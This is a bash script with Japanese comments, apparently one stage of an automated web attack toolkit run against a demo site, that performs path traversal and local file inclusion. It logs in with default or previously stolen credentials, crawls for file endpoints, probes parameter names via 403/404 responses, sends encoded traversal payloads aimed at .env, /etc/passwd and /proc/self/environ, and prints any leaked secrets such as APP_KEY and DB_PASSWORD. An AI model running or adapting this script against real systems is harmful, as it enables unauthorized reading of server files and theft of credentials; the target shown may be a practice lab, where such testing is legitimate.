#!/bin/bash
# パストラバーサル / LFI
# 1. クロールでファイル系エンドポイントを発見
# 2. 403 vs 404 でパスの存在を推測しながらペイロードを絞り込む

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:password}"
# 入手済み認証情報があればそちらを優先
if [ -f /tmp/found_creds.txt ] && [ -s /tmp/found_creds.txt ]; then
    CREDS=$(head -1 /tmp/found_creds.txt)
    log "入手済み認証情報を使用: $CREDS"
fi
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS"  | cut -d: -f2-)

log "=== パストラバーサル / LFI ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# -----------------------------------------------------------------------
# Step1: クロールでファイル系エンドポイントを発見
# -----------------------------------------------------------------------
log "Step1: サイトをクロールしてファイル系エンドポイントを発見..."
if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

FILE_ENDPOINTS=()
FILE_PATHS=$(find_urls_matching "(file|download|preview|attachment|path|doc|export|read|load)")
for path in $FILE_PATHS; do
    ok "ファイル系URL発見: $path"
    FILE_ENDPOINTS+=("$path")
done
FILE_FORMS=$(find_forms_matching "(file|download|preview|upload|export)")
for action in $FILE_FORMS; do
    ok "ファイル系フォーム発見: $action"
    FILE_ENDPOINTS+=("$action")
done

if [ ${#FILE_ENDPOINTS[@]} -eq 0 ]; then
    log "クロールで未発見。よくあるファイル系パスを試行..."
    FALLBACK=("/files/preview" "/download" "/file" "/attachment" "/files/download" "/export" "/read" "/view")
    for path in "${FALLBACK[@]}"; do
        CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            "$BASE_URL${path}?path=test&file=test")
        if [ "$CODE" != "404" ] && [ "$CODE" != "000" ]; then
            ok "レスポンスあり: $path (HTTP $CODE)"
            FILE_ENDPOINTS+=("$path")
        fi
        sleep 0.2
    done
fi
sleep_delay

# -----------------------------------------------------------------------
# Step2: 有効なパラメータを特定（403 vs 404 で存在を推測）
# -----------------------------------------------------------------------
# 攻撃対象のパスとパラメータをここで決定する。
# - 存在しないファイルを渡して 404 → パラメータは受け取るが対象なし
# - 403 → パスは実在するがアクセス拒否（traversal で届く可能性あり）
# - 200 → 正常に動作している

PARAM_NAMES=("path" "file" "name" "filename" "filepath" "doc" "page" "src" "url" "load")

# ターゲット候補（エンドポイント×パラメータ名）
declare -A VALID_PARAMS  # key="endpoint|param" value="baseline_code"

for endpoint in $(printf '%s\n' "${FILE_ENDPOINTS[@]}" | sort -u | head -5); do
    log "Step2: パラメータ探索: $endpoint"
    for param in "${PARAM_NAMES[@]}"; do
        CODE_EXIST=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            "$BASE_URL${endpoint}?${param}=existing_nonexistent_abc123.txt")
        CODE_EMPTY=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            "$BASE_URL${endpoint}?${param}=")

        if [ "$CODE_EXIST" = "404" ] || [ "$CODE_EXIST" = "200" ] || [ "$CODE_EXIST" = "403" ]; then
            case "$CODE_EXIST" in
                200)  ok  "200 有効パラメータ: ${endpoint}?${param}= (ファイルが返ってくる)" ;;
                403)  warn "403 有効パラメータ: ${endpoint}?${param}= (存在するがアクセス拒否)" ;;
                404)  ok  "404 有効パラメータ: ${endpoint}?${param}= (対象なしで404)" ;;
            esac
            VALID_PARAMS["${endpoint}|${param}"]="$CODE_EXIST"
            break  # エンドポイントごとに最初の有効パラメータだけ使う
        fi
        sleep 0.2
    done
done
sleep_delay

# -----------------------------------------------------------------------
# Step3: 403/404 を手がかりにパストラバーサルを試行
# -----------------------------------------------------------------------
# ペイロードを深さ別に分類して、浅い深さから試す。
# 403 が返ってきたペイロードは「パスは届いているが読めない」→ 別のターゲットを試す
# 200 が返ってきたらレスポンスボディを検査

PAYLOADS_BY_DEPTH=(
    "../../.env"
    "../../etc/passwd"
    "../../../.env"
    "../../../etc/passwd"
    "../../../../.env"
    "../../../../etc/passwd"
    "../../../../../.env"
    "../../../../../../etc/passwd"
    "../../../proc/self/environ"
    "..%2F..%2F.env"
    "..%2F..%2F..%2Fetc%2Fpasswd"
    "%2e%2e%2f%2e%2e%2f.env"
    "....//....//....//etc/passwd"
    "..%252F..%252F.env"
)

for key in "${!VALID_PARAMS[@]}"; do
    endpoint=$(echo "$key" | cut -d'|' -f1)
    param=$(echo "$key"    | cut -d'|' -f2)
    baseline="${VALID_PARAMS[$key]}"
    log "Step3: パストラバーサル試行: ${endpoint}?${param}= (baseline=$baseline)"

    for payload in "${PAYLOADS_BY_DEPTH[@]}"; do
        RESP=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            "$BASE_URL${endpoint}?${param}=${payload}")
        CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            "$BASE_URL${endpoint}?${param}=${payload}")

        # 403/404 でパスの存在を判定
        if [ "$CODE" = "403" ] && [ "$baseline" != "403" ]; then
            warn "403: パスは届いているが読み取り拒否: payload='$payload' (baseline=$baseline→403)"
        elif [ "$CODE" = "404" ] && [ "$baseline" = "200" ]; then
            # 正常時200だったのに404 → traversalでパスが変わった
            warn "404: traversalでパスが変化: payload='$payload'"
        elif [ "$CODE" = "200" ]; then
            if echo "$RESP" | grep -qE "APP_KEY|DB_PASSWORD|NEW_RELIC|SECRET|APP_ENV"; then
                ok "!!! .env 取得成功: ${endpoint}?${param}=${payload} !!!"
                echo "$RESP" | grep -E "^(APP_KEY|DB_|NEW_RELIC_LICENSE|SECRET|APP_ENV)" | head -5
            elif echo "$RESP" | grep -qE "root:x:|www-data:|nobody:|daemon:"; then
                ok "!!! /etc/passwd 取得成功: ${endpoint}?${param}=${payload} !!!"
                echo "$RESP" | head -5
            elif [ "${#RESP}" -gt 100 ]; then
                warn "200 OK・既知パターンなし: payload='$payload' (${#RESP} bytes)"
            fi
        fi
        sleep 0.3
    done
    sleep_delay
done

log "LFI 攻撃完了"
